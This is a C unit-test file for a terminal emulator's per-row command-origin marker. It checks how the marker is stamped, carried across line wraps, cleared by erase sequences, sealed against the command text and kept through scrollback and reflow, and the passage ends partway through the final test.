/* tests/test_term_origin.c -- the per-row command origin id (TermRow.origin):
 * the stamp, the auto-wrap that carries it and the erases that clear it.
 * docs/superpowers/specs/2026-12-05-ai-command-marker-design.md sections 5, 6.
 * Native, `make test`. */

#include "test_framework.h"
#include "term.h"
#include "term_origin.h"
#include "term_extract.h"
#include <stdio.h>
#include <string.h>

_Static_assert(sizeof(TermRow) == 40, "TermRow must stay 40 bytes");

static void feed(Terminal *t, const char *s)
{
    term_process(t, s, strlen(s));
}

static TermRow *screen_row(Terminal *t, int r)
{
    return t->lines[term_screen_to_phys(t, r)];
}

static void feed_n(Terminal *t, char c, int n)
{
    for (int i = 0; i < n; i++) term_process(t, &c, 1);
}

/* How many live ring rows (history and screen) carry `id`. */
static int ring_count(Terminal *t, uint16_t id)
{
    int n = 0;
    for (int i = 0; i < t->lines_count; i++) {
        TermRow *r = t->lines[(t->lines_start + i) % t->lines_capacity];
        if (r && r->origin == id) n++;
    }
    return n;
}

static bool all_screen_zero(Terminal *t)
{
    for (int r = 0; r < t->rows; r++)
        if (screen_row(t, r)->origin != 0) return false;
    return true;
}

int test_origin_row_size_unchanged(void)
{
    TEST_BEGIN();
    ASSERT_EQ((int)sizeof(TermRow), 40);
    TEST_END();
}

int test_origin_init_state(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    ASSERT_EQ(t->origin_next, 1);
    ASSERT_EQ(t->origin_open, 0);
    ASSERT_TRUE(all_screen_zero(t));
    term_free(t);
    TEST_END();
}

int test_origin_stamp_cursor_row(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "$ ");
    for (int r = 0; r < 5; r++) screen_row(t, r)->dirty = false;
    uint16_t id = term_origin_stamp(t, NULL);
    ASSERT_TRUE(id != 0);
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    ASSERT_TRUE(screen_row(t, 0)->dirty);
    for (int r = 1; r < 5; r++) ASSERT_EQ(screen_row(t, r)->origin, 0);
    ASSERT_EQ(t->origin_open, id);
    term_free(t);
    TEST_END();
}

int test_origin_stamp_ids_differ_and_seal_previous(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    uint16_t a = term_origin_stamp(t, NULL);
    feed(t, "\r\n");
    uint16_t b = term_origin_stamp(t, NULL);
    ASSERT_TRUE(a != 0 && b != 0 && a != b);
    ASSERT_EQ(t->origin_open, b);
    term_free(t);
    TEST_END();
}

int test_origin_stamp_wraps_to_one(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    t->origin_next = 65535;
    ASSERT_EQ(term_origin_stamp(t, NULL), 65535);
    ASSERT_EQ(term_origin_stamp(t, NULL), 1);
    term_free(t);
    TEST_END();
}

int test_origin_stamp_refused(void)
{
    TEST_BEGIN();
    ASSERT_EQ(term_origin_stamp(NULL, NULL), 0);
    Terminal *t = term_init(5, 20, 10);
    feed(t, "\x1b[?1049h");
    ASSERT_EQ(term_origin_stamp(t, NULL), 0);
    ASSERT_EQ(ring_count(t, 1), 0);
    ASSERT_EQ(t->origin_open, 0);
    feed(t, "\x1b[?1049l");
    ASSERT_EQ(ring_count(t, 1), 0);
    t->cursor.row = t->rows;
    ASSERT_EQ(term_origin_stamp(t, NULL), 0);
    ASSERT_EQ(ring_count(t, 1), 0);
    term_free(t);
    TEST_END();
}

int test_origin_wrap_echo_three_rows(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, NULL);
    feed_n(t, 'a', 45);
    for (int r = 0; r < 3; r++) ASSERT_EQ(screen_row(t, r)->origin, id);
    feed(t, "\r\n");
    feed_n(t, 'b', 50);
    ASSERT_EQ(screen_row(t, 3)->origin, 0);
    ASSERT_EQ(screen_row(t, 4)->origin, 0);
    ASSERT_EQ(ring_count(t, id), 3);
    term_free(t);
    TEST_END();
}

int test_origin_wrap_prompt_ends_at_edge(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed_n(t, 'p', 18);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "ls");
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    ASSERT_EQ(screen_row(t, 1)->origin, id);
    term_free(t);
    TEST_END();
}

int test_origin_wrap_wide_pad(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, NULL);
    feed_n(t, 'a', 17);
    feed(t, "\xE6\x97\xA5");   /* U+65E5, width 2, one column left */
    ASSERT_TRUE(screen_row(t, 0)->wide_pad);
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    ASSERT_EQ(screen_row(t, 1)->origin, id);
    term_free(t);
    TEST_END();
}

int test_origin_wrap_from_unmarked_leaves_target(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "\x1b[2;1Hxxxxx");            /* row 1 already shows what the wrap writes */
    screen_row(t, 1)->origin = 7;
    feed(t, "\x1b[1;1H");
    feed_n(t, 'x', 25);
    ASSERT_EQ(screen_row(t, 1)->origin, 7);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    term_free(t);
    TEST_END();
}

int test_origin_wrap_user_line_after_echo_unmarked(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "ls\r\n");
    feed_n(t, 'u', 45);
    ASSERT_EQ(ring_count(t, id), 1);
    for (int r = 1; r < 5; r++) ASSERT_EQ(screen_row(t, r)->origin, 0);
    term_free(t);
    TEST_END();
}

int test_origin_erase_ed2_and_clear_wipe_open(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "\r\n\r\n");
    ASSERT_TRUE(term_origin_stamp(t, NULL) != 0);
    feed(t, "\x1b[2J");
    ASSERT_TRUE(all_screen_zero(t));
    term_free(t);

    t = term_init(5, 20, 10);
    feed(t, "\r\n\r\n");
    ASSERT_TRUE(term_origin_stamp(t, NULL) != 0);
    feed(t, "\x1b[H\x1b[J");
    ASSERT_TRUE(all_screen_zero(t));
    term_free(t);
    TEST_END();
}

int test_origin_erase_transient_prompt_keeps_open(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "\r\n\r\n$ ");
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "cmd\r\n");
    feed(t, "\r\x1b[1A\x1b[J");
    ASSERT_EQ(screen_row(t, 2)->origin, id);
    term_free(t);
    TEST_END();
}

int test_origin_erase_ed0_ed1_clear_other_rows(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "\r\n\r\n");
    uint16_t id = term_origin_stamp(t, NULL);
    screen_row(t, 0)->origin = 5;
    screen_row(t, 4)->origin = 5;
    feed(t, "\x1b[J");
    ASSERT_EQ(screen_row(t, 4)->origin, 0);
    ASSERT_EQ(screen_row(t, 2)->origin, id);
    ASSERT_EQ(screen_row(t, 0)->origin, 5);
    feed(t, "\x1b[1J");
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    ASSERT_EQ(screen_row(t, 2)->origin, id);
    /* An open id on a row below the cursor goes too (review of 2026-12-12):
     * what the erase left there is not the echo. */
    screen_row(t, 3)->origin = id;
    feed(t, "\x1b[J");
    ASSERT_EQ(screen_row(t, 3)->origin, 0);
    screen_row(t, 1)->origin = id;
    feed(t, "\x1b[1J");
    ASSERT_EQ(screen_row(t, 1)->origin, 0);
    term_free(t);
    TEST_END();
}

int test_origin_erase_in_line_open_keeps(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 10);
    feed(t, "abcdef");
    uint16_t id = term_origin_stamp(t, NULL);
    /* An open id survives every erase and edit of its own (non-continuation)
     * row: a transient prompt repaints the stamped row. */
    const char *seqs[] = {"\x1b[K", "\x1b[1K", "\x1b[2K", "\x1b[3X", "\x1b[2@", "\x1b[2P"};
    for (size_t i = 0; i < sizeof(seqs) / sizeof(seqs[0]); i++) {
        feed(t, seqs[i]);
        ASSERT_EQ(screen_row(t, 0)->origin, id);
    }
    term_free(t);
    TEST_END();
}

/* A sealed run on row 0 of a 5x20 screen; `seq` then runs with the cursor on it. */
static uint16_t sealed_then(Terminal *t, const char *seq)
{
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls -la");
    feed(t, "ls -la\r\nout\r\n$ ");
    term_origin_seal(t);
    feed(t, "\x1b[H");
    feed(t, seq);
    return id;
}

int test_origin_erase_sealed_whole_row_clears(void)
{
    TEST_BEGIN();
    const char *whole[] = {"\x1b[2K", "\x1b[K", "\x1b[1C\x1b[1K\x1b[1;1H\x1b[K",
                           "\x1b[J", "\x1b[1;20H\x1b[1K", "\x1b[1;10H\x1b[1J"};
    for (size_t i = 0; i < sizeof(whole) / sizeof(whole[0]); i++) {
        Terminal *t = term_init(5, 20, 10);
        uint16_t id = sealed_then(t, whole[i]);
        ASSERT_EQ(screen_row(t, 0)->origin, 0);
        ASSERT_EQ(ring_count(t, id), 0);
        term_free(t);
    }
    TEST_END();
}

int test_origin_erase_sealed_partial_keeps(void)
{
    TEST_BEGIN();
    /* ConPTY repaints by erasing from the end of the text: an erase that
     * removes only blank cells keeps the mark. One that removes a counted cell
     * clears it (final review of 2026-12-12, rule 5): the text changed. */
    const char *keeps[] = {"\x1b[1;9H\x1b[K", "\x1b[1;9H\x1b[J", "\x1b[1;9H\x1b[3X"};
    for (size_t i = 0; i < sizeof(keeps) / sizeof(keeps[0]); i++) {
        Terminal *t = term_init(5, 20, 10);
        uint16_t id = sealed_then(t, keeps[i]);
        ASSERT_EQ(screen_row(t, 0)->origin, id);
        term_free(t);
    }
    const char *clears[] = {"\x1b[1;3H\x1b[1K", "\x1b[2X", "\x1b[1;5H\x1b[2P",
                            "\x1b[1;8H\x1b[K", "\x1b[1;5H\x1b[2@"};
    for (size_t i = 0; i < sizeof(clears) / sizeof(clears[0]); i++) {
        Terminal *t = term_init(5, 20, 10);
        uint16_t id = sealed_then(t, clears[i]);
        ASSERT_TRUE(screen_row(t, 0)->origin != id);
        term_free(t);
    }
    TEST_END();
}

int test_origin_scroll_and_recycle(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(3, 10, 2);
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "a\r\nb\r\nc\r\nd\r\n");
    ASSERT_EQ(ring_count(t, id), 1);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    feed(t, "e\r\nf\r\ng\r\nh\r\n");
    ASSERT_EQ(ring_count(t, id), 0);
    term_free(t);
    TEST_END();
}

int test_origin_ris_clears_screen_keeps_history(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(3, 10, 5);
    uint16_t hist = term_origin_stamp(t, "a");
    feed(t, "a\r\nb\r\nc\r\nd");
    term_origin_seal(t);
    uint16_t scr = term_origin_stamp(t, NULL);
    ASSERT_TRUE(scr != hist);
    ASSERT_EQ(screen_row(t, 2)->origin, scr);
    feed(t, "\x1b" "c");
    ASSERT_TRUE(all_screen_zero(t));
    ASSERT_EQ(ring_count(t, hist), 1);
    term_free(t);
    TEST_END();
}

int test_origin_ed3_drops_history_keeps_screen(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(3, 10, 5);
    t->ed3_clears = true;
    uint16_t hist = term_origin_stamp(t, "a");
    feed(t, "a\r\nb\r\nc\r\nd");
    term_origin_seal(t);
    uint16_t scr = term_origin_stamp(t, NULL);
    feed(t, "\x1b[3J");
    ASSERT_EQ(ring_count(t, hist), 0);
    ASSERT_EQ(screen_row(t, 2)->origin, scr);
    term_free(t);
    TEST_END();
}

int test_origin_reconnect_push_keeps(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(3, 10, 10);
    uint16_t id = term_origin_stamp(t, NULL);
    term_push_screen_to_scrollback(t);
    ASSERT_EQ(ring_count(t, id), 1);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    term_free(t);
    TEST_END();
}

int test_origin_alt_round_trip_keeps_primary(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(3, 10, 5);
    uint16_t id = term_origin_stamp(t, NULL);
    feed(t, "\x1b[?1049h");
    feed(t, "vim\x1b[2J");
    feed(t, "\x1b[?1049l");
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    term_free(t);
    TEST_END();
}

int test_origin_extract_unchanged(void)
{
    TEST_BEGIN();
    char a[256], b[256];
    Terminal *t = term_init(5, 20, 10);
    feed(t, "$ ");
    feed(t, "ls\r\nfoo\r\n");
    term_extract_last_n(t, 10, a, sizeof a);
    term_free(t);
    t = term_init(5, 20, 10);
    feed(t, "$ ");
    ASSERT_TRUE(term_origin_stamp(t, NULL) != 0);
    feed(t, "ls\r\nfoo\r\n");
    term_extract_last_n(t, 10, b, sizeof b);
    term_free(t);
    ASSERT_STR_EQ(a, b);
    TEST_END();
}

/* ---- Task 2: the seal, the print and the paint query ------------------ */

#include <stdlib.h>

#define MAXRUNS 16

static int runs_of(Terminal *t, TermOriginRun *out)
{
    return term_origin_view_runs(t, out, MAXRUNS);
}

/* Logical (ring) index of the first live row carrying `id`, or -1. */
static int ring_first(Terminal *t, uint16_t id)
{
    for (int i = 0; i < t->lines_count; i++) {
        TermRow *r = t->lines[(t->lines_start + i) % t->lines_capacity];
        if (r && r->origin == id) return i;
    }
    return -1;
}

static TermRow *ring_row(Terminal *t, int i)
{
    return t->lines[(t->lines_start + i) % t->lines_capacity];
}

/* Scroll the view so logical row `top` is its first row. */
static void view_top(Terminal *t, int top)
{
    t->scrollback_offset = (t->lines_count - t->rows) - top;
}

/* "$ ", stamp, the echo, a newline, `lines` output lines, a prompt, seal. */
static uint16_t run_cycle(Terminal *t, const char *echo, int lines, const char *seal)
{
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, seal);
    feed(t, echo);
    feed(t, "\r\n");
    for (int i = 0; i < lines; i++) feed(t, "out\r\n");
    feed(t, "$ ");
    term_origin_seal(t);
    return id;
}

int test_origin_seal_after_output(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 500);
    uint16_t id = run_cycle(t, "ls -la /tmp", 100, "ls -la /tmp");
    ASSERT_TRUE(id != 0);
    ASSERT_EQ(t->origin_open, 0);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    int l = ring_first(t, id);
    ASSERT_TRUE(l >= 0);
    view_top(t, l);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].id, id);
    ASSERT_EQ(runs[0].first_row, 0);
    ASSERT_EQ(runs[0].last_row, 0);
    ASSERT_TRUE(runs[0].starts_here);
    ASSERT_TRUE(runs[0].ends_here);
    term_free(t);
    TEST_END();
}

int test_origin_seal_check_prefix_absent_and_cuf_blanks(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    uint16_t id = term_origin_stamp(t, "ls -la");
    feed(t, "ls\x1b[1C-la\r\n$ ");
    term_origin_seal(t);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

int test_origin_seal_check_fails_rewritten(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls -la");
    feed(t, "ls -la");
    feed(t, "\r\x1b[K$ echo other");
    screen_row(t, 0)->dirty = false;
    term_origin_seal(t);
    ASSERT_EQ(t->origin_open, 0);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    ASSERT_TRUE(screen_row(t, 0)->dirty);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

static bool echo_seals(const char *echo, const char *cmd)
{
    Terminal *t = term_init(10, 80, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, echo);
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    bool ok = t->origin_seals[id % TERM_ORIGIN_SEALS].id == id;
    term_free(t);
    return ok;
}

int test_origin_seal_check_first_16(void)
{
    TEST_BEGIN();
    const char *cmd  = "abcdefghijklmnopqrstuvwxyz0123456789ABCD";
    const char *bad10 = "abcdefghiXklmnopqrstuvwxyz0123456789ABCD";
    const char *bad30 = "abcdefghijklmnopqrstuvwxyz01X3456789ABCD";
    ASSERT_EQ((int)strlen(cmd), 40);
    ASSERT_TRUE(echo_seals(cmd, cmd));
    ASSERT_TRUE(!echo_seals(bad10, cmd));
    /* Exact equality (final review of 2026-12-12): all the codepoints count. */
    ASSERT_TRUE(!echo_seals(bad30, cmd));
    TEST_END();
}

int test_origin_seal_wide_and_mark(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "echo \xE6\x97\xA5\xE6\x9C\xAC" "e\xCC\x81");
    feed(t, "echo \xE6\x97\xA5\xE6\x9C\xAC" "e\xCC\x81\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

int test_origin_seal_empty_command_fails(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    uint16_t id = run_cycle(t, "ls", 1, "   ");
    ASSERT_EQ(ring_count(t, id), 0);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, 0);
    ASSERT_EQ(t->origin_open, 0);
    term_free(t);
    TEST_END();
}

int test_origin_print_survives_sgr_and_same_text(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    uint16_t id = run_cycle(t, "ls -la", 2, "ls -la");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    feed(t, "\x1b[H\x1b[32m$ \x1b[0mls \x1b[1m-la\x1b[0m");
    ASSERT_EQ(runs_of(t, runs), 1);
    feed(t, "\x1b[H$ ls -la\x1b[K");
    ASSERT_EQ(runs_of(t, runs), 1);
    feed(t, "\x1b[H$ ls -lb\x1b[K");
    ASSERT_EQ(runs_of(t, runs), 0);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);     /* a changed character clears the id */
    (void)id;
    term_free(t);
    TEST_END();
}

int test_origin_runs_two_adjacent(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    uint16_t a = run_cycle(t, "a", 0, "a");
    uint16_t b = run_cycle(t, "b", 0, "b");
    ASSERT_TRUE(a != b);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 2);
    ASSERT_EQ(runs[0].id, a);
    ASSERT_EQ(runs[1].id, b);
    ASSERT_EQ(runs[0].first_row, 0);
    ASSERT_EQ(runs[0].last_row, 0);
    ASSERT_EQ(runs[1].first_row, 1);
    ASSERT_EQ(runs[1].last_row, 1);
    for (int i = 0; i < 2; i++) {
        ASSERT_TRUE(runs[i].starts_here);
        ASSERT_TRUE(runs[i].ends_here);
    }
    term_free(t);
    TEST_END();
}

int test_origin_runs_scrolled_view(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 10, 500);
    for (int i = 0; i < 15; i++) feed(t, "x\r\n");
    uint16_t id = run_cycle(t, "abcdefghijklmnopqrstuvwxyz", 20,
                            "abcdefghijklmnopqrstuvwxyz");
    ASSERT_EQ(ring_count(t, id), 3);
    int l0 = ring_first(t, id);
    ASSERT_TRUE(l0 >= 9);
    TermOriginRun runs[MAXRUNS];
    view_top(t, l0 + 2);                 /* only the last row, at view row 0 */
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 0);
    ASSERT_EQ(runs[0].last_row, 0);
    ASSERT_TRUE(!runs[0].starts_here);
    ASSERT_TRUE(runs[0].ends_here);
    view_top(t, l0 - 9);                 /* only the first row, at the bottom */
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 9);
    ASSERT_EQ(runs[0].last_row, 9);
    ASSERT_TRUE(runs[0].starts_here);
    ASSERT_TRUE(!runs[0].ends_here);
    view_top(t, l0);                     /* all three */
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].last_row - runs[0].first_row, 2);
    ASSERT_TRUE(runs[0].starts_here && runs[0].ends_here);
    term_free(t);
    TEST_END();
}

/* A run whose seal slot went to another id: no bar, on screen or in history. */
int test_origin_runs_evicted_on_screen_hidden(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 500);
    uint16_t id = run_cycle(t, "ls", 1, "ls");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    t->origin_seals[id % TERM_ORIGIN_SEALS].id = (uint16_t)(id + TERM_ORIGIN_SEALS);
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

int test_origin_reused_id_old_row_hidden(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    t->origin_next = 9;
    uint16_t one = run_cycle(t, "echo one", 2, "echo one");
    t->origin_next = 9;
    uint16_t two = run_cycle(t, "echo two", 2, "echo two");
    ASSERT_EQ(one, 9);
    ASSERT_EQ(two, 9);
    /* The seal of the second run took the id off the old rows outside it. */
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 3);
    term_free(t);
    TEST_END();
}

int test_origin_reused_id_same_text_old_row_hidden(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    t->origin_next = 9;
    run_cycle(t, "echo same", 2, "echo same");
    t->origin_next = 9;
    run_cycle(t, "echo same", 2, "echo same");
    /* The old row has the same text and the same id; only one bar is drawn. */
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].first_row, 3);
    term_free(t);
    TEST_END();
}

int test_origin_seal_while_alt_up(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "vim x");
    feed(t, "vim x\r\n");
    feed(t, "\x1b[?1049h");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_origin_seal(t);
    ASSERT_EQ(t->origin_open, 0);
    ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
    feed(t, "\x1b[?1049l");
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].id, id);
    term_free(t);
    TEST_END();
}

int test_origin_open_run_drawn_only_when_it_shows_the_command(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 50);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, "ls -la");
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);          /* before the echo arrives: no bar */
    feed(t, "ls");
    ASSERT_EQ(runs_of(t, runs), 0);          /* the echo is not complete yet */
    feed(t, " -la");
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].id, id);
    screen_row(t, 0)->cells[3].codepoint = (uint32_t)'Q';
    ASSERT_EQ(runs_of(t, runs), 0);          /* rewritten while running: gone */
    ASSERT_EQ(term_origin_view_runs(NULL, runs, MAXRUNS), 0);
    term_free(t);
    TEST_END();
}

int test_origin_open_run_keeps_first_16_codepoints(void)
{
    TEST_BEGIN();
    /* The 16 kept codepoints straddle the row boundary (20 columns). */
    const char *cmd = "abcdefghijklmnopqrstuvwxyz";
    Terminal *t = term_init(6, 20, 10);
    feed_n(t, 'p', 8);
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, cmd);
    ASSERT_TRUE(id != 0);
    feed(t, "abcdefghijklmnopqrstuvwxyz");
    ASSERT_EQ(ring_count(t, id), 2);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    ASSERT_EQ(runs[0].last_row - runs[0].first_row, 1);
    term_origin_seal(t);
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

#define PS51_FIX "tests/fixtures/conpty_ps51_commands.bin"

int test_origin_ps51_fixture(void)
{
    TEST_BEGIN();
    FILE *f = fopen(PS51_FIX, "rb");
    if (!f) {
        if (getenv("CI")) { ASSERT_TRUE(0); }
        printf("  [ps51 fixture] %s not readable from cwd -- skipping\n", PS51_FIX);
        TEST_END();
    }
    char buf[2048];
    size_t len = fread(buf, 1u, sizeof buf, f);
    fclose(f);
    ASSERT_EQ(len, 1042u);
    /* The captured line shows the command and then the next one typed straight
     * after it ("...PredictionViewStyleGet-Command pwsh ..."). Exact equality
     * (final review of 2026-12-12): sealed against the first command alone it
     * gets no bar; sealed against the whole line it gets one over two rows. */
    const char *first = "Get-PSReadLineOption | Select-Object PredictionSource, PredictionViewStyle";
    const char *whole = "Get-PSReadLineOption | Select-Object PredictionSource, PredictionViewStyle"
                        "Get-Command pwsh -ErrorAction SilentlyContinue";
    for (int pass = 0; pass < 2; pass++) {
        Terminal *t = term_init(29, 71, 500);
        ASSERT_NOT_NULL(t);
        if (!t) { TEST_END(); }
        term_process(t, buf, 634);
        uint16_t id = term_origin_stamp(t, pass ? whole : first);
        ASSERT_TRUE(id != 0);
        term_process(t, buf + 634, 940 - 634);
        term_origin_seal(t);
        term_process(t, buf + 940, len - 940);
        int marked = 0;
        for (int r = 0; r < t->rows; r++) {
            TermRow *row = screen_row(t, r);
            if (row->origin == id) marked++;
            else ASSERT_EQ(row->origin, 0);
        }
        TermOriginRun runs[MAXRUNS];
        if (pass == 0) {
            ASSERT_EQ(marked, 0);
            ASSERT_EQ(runs_of(t, runs), 0);
        } else {
            ASSERT_EQ(marked, 2);
            ASSERT_EQ(t->origin_seals[id % TERM_ORIGIN_SEALS].id, id);
            ASSERT_EQ(runs_of(t, runs), 1);
            ASSERT_EQ(runs[0].last_row - runs[0].first_row, 1);
        }
        term_free(t);
    }
    TEST_END();
}

/* ---- Task 3: reflow carries origins ------------------------------------ */

/* "$ " + a 58-character command (60 cells), stamped, echoed, then a prompt
 * and the seal. 10 rows x 40 columns: two rows carry the id. */
static const char CMD58[] =
    "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUV";

static uint16_t sealed_cmd(Terminal *t, const char *cmd)
{
    feed(t, "$ ");
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, cmd);
    feed(t, "\r\n$ ");
    term_origin_seal(t);
    return id;
}

static int reflow_check(TermAnchor anchor)
{
    Terminal *t = term_init(10, 40, 100);
    t->anchor = anchor;
    uint16_t id = sealed_cmd(t, CMD58);
    TermOriginRun runs[MAXRUNS];
    int fail = 0;
    if (ring_count(t, id) != 2 || runs_of(t, runs) != 1) fail |= 1;
    if (!term_resize(t, 10, 20)) fail |= 2;
    if (ring_count(t, id) != 3 || runs_of(t, runs) != 1) fail |= 4;
    if (!term_resize(t, 10, 80)) fail |= 8;
    if (ring_count(t, id) != 1 || runs_of(t, runs) != 1) fail |= 16;
    if (!term_resize(t, 10, 40)) fail |= 32;
    if (ring_count(t, id) != 2 || runs_of(t, runs) != 1) fail |= 64;
    term_free(t);
    return fail;
}

int test_origin_reflow_narrow_wide_back(void)
{
    TEST_BEGIN();
    ASSERT_EQ(reflow_check(TERM_ANCHOR_BOTTOM), 0);
    TEST_END();
}

int test_origin_reflow_top_mode_same(void)
{
    TEST_BEGIN();
    ASSERT_EQ(reflow_check(TERM_ANCHOR_TOP), 0);
    TEST_END();
}

int test_origin_reflow_top_straddle_keeps_both_halves(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(5, 20, 100);
    t->anchor = TERM_ANCHOR_TOP;
    feed(t, ".\r\n..\r\n...\r\n....\r\n");
    const char *cmd = "abcdefghijklmnopqrstuvwxyz0123";
    uint16_t id = term_origin_stamp(t, cmd);
    feed(t, cmd);
    feed(t, "\r\n,\r\n,,\r\n,,,\r\n$ ");
    term_origin_seal(t);
    ASSERT_EQ(ring_count(t, id), 2);
    ASSERT_EQ(screen_row(t, 0)->origin, id);
    ASSERT_TRUE(term_resize(t, 5, 25));
    ASSERT_EQ(ring_count(t, id), 2);
    /* The reflow splits a line at the old screen top (the second half is no
     * continuation any more), so each half is its own run and neither has
     * the stored print: no bar. A lost bar is accepted (review of 2026-12-12);
     * a half drawn as if it were the whole command is not. */
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 0);
    term_free(t);
    TEST_END();
}

int test_origin_reflow_unmarked_join_stays_unmarked(void)
{
    TEST_BEGIN();
    Terminal *t = term_init(10, 40, 100);
    feed(t, "$ plain old unmarked output line that is long\r\n");
    uint16_t id = sealed_cmd(t, "ls -la");
    ASSERT_TRUE(term_resize(t, 10, 10));
    ASSERT_TRUE(term_resize(t, 10, 40));
    ASSERT_EQ(ring_count(t, id), 1);
    ASSERT_EQ(screen_row(t, 0)->origin, 0);
    ASSERT_EQ(screen_row(t, 1)->origin, 0);
    ASSERT_EQ(screen_row(t, 2)->origin, id);
    TermOriginRun runs[MAXRUNS];
    ASSERT_EQ(runs_of(t, runs), 1);
    term_free(t);
    TEST_END();
}

int test_origin_reflow_empty_marked_row(void)
{
    TEST_BEGIN();
